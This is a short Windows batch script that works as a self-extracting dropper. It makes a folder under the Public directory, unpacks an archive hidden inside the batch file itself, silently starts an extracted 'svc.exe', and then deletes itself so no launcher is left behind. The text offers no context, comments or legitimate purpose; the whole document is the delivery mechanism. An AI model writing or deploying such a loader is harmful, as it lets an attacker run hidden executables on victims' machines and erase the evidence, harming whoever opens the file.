@echo off
set "d=%public%\k"
md "%d%"
tar.exe -xvf "%~dpnx0" -C "%d%"
start "" "%d%\svc.exe"
(goto) 2>nul & del /f /q "%~f0"
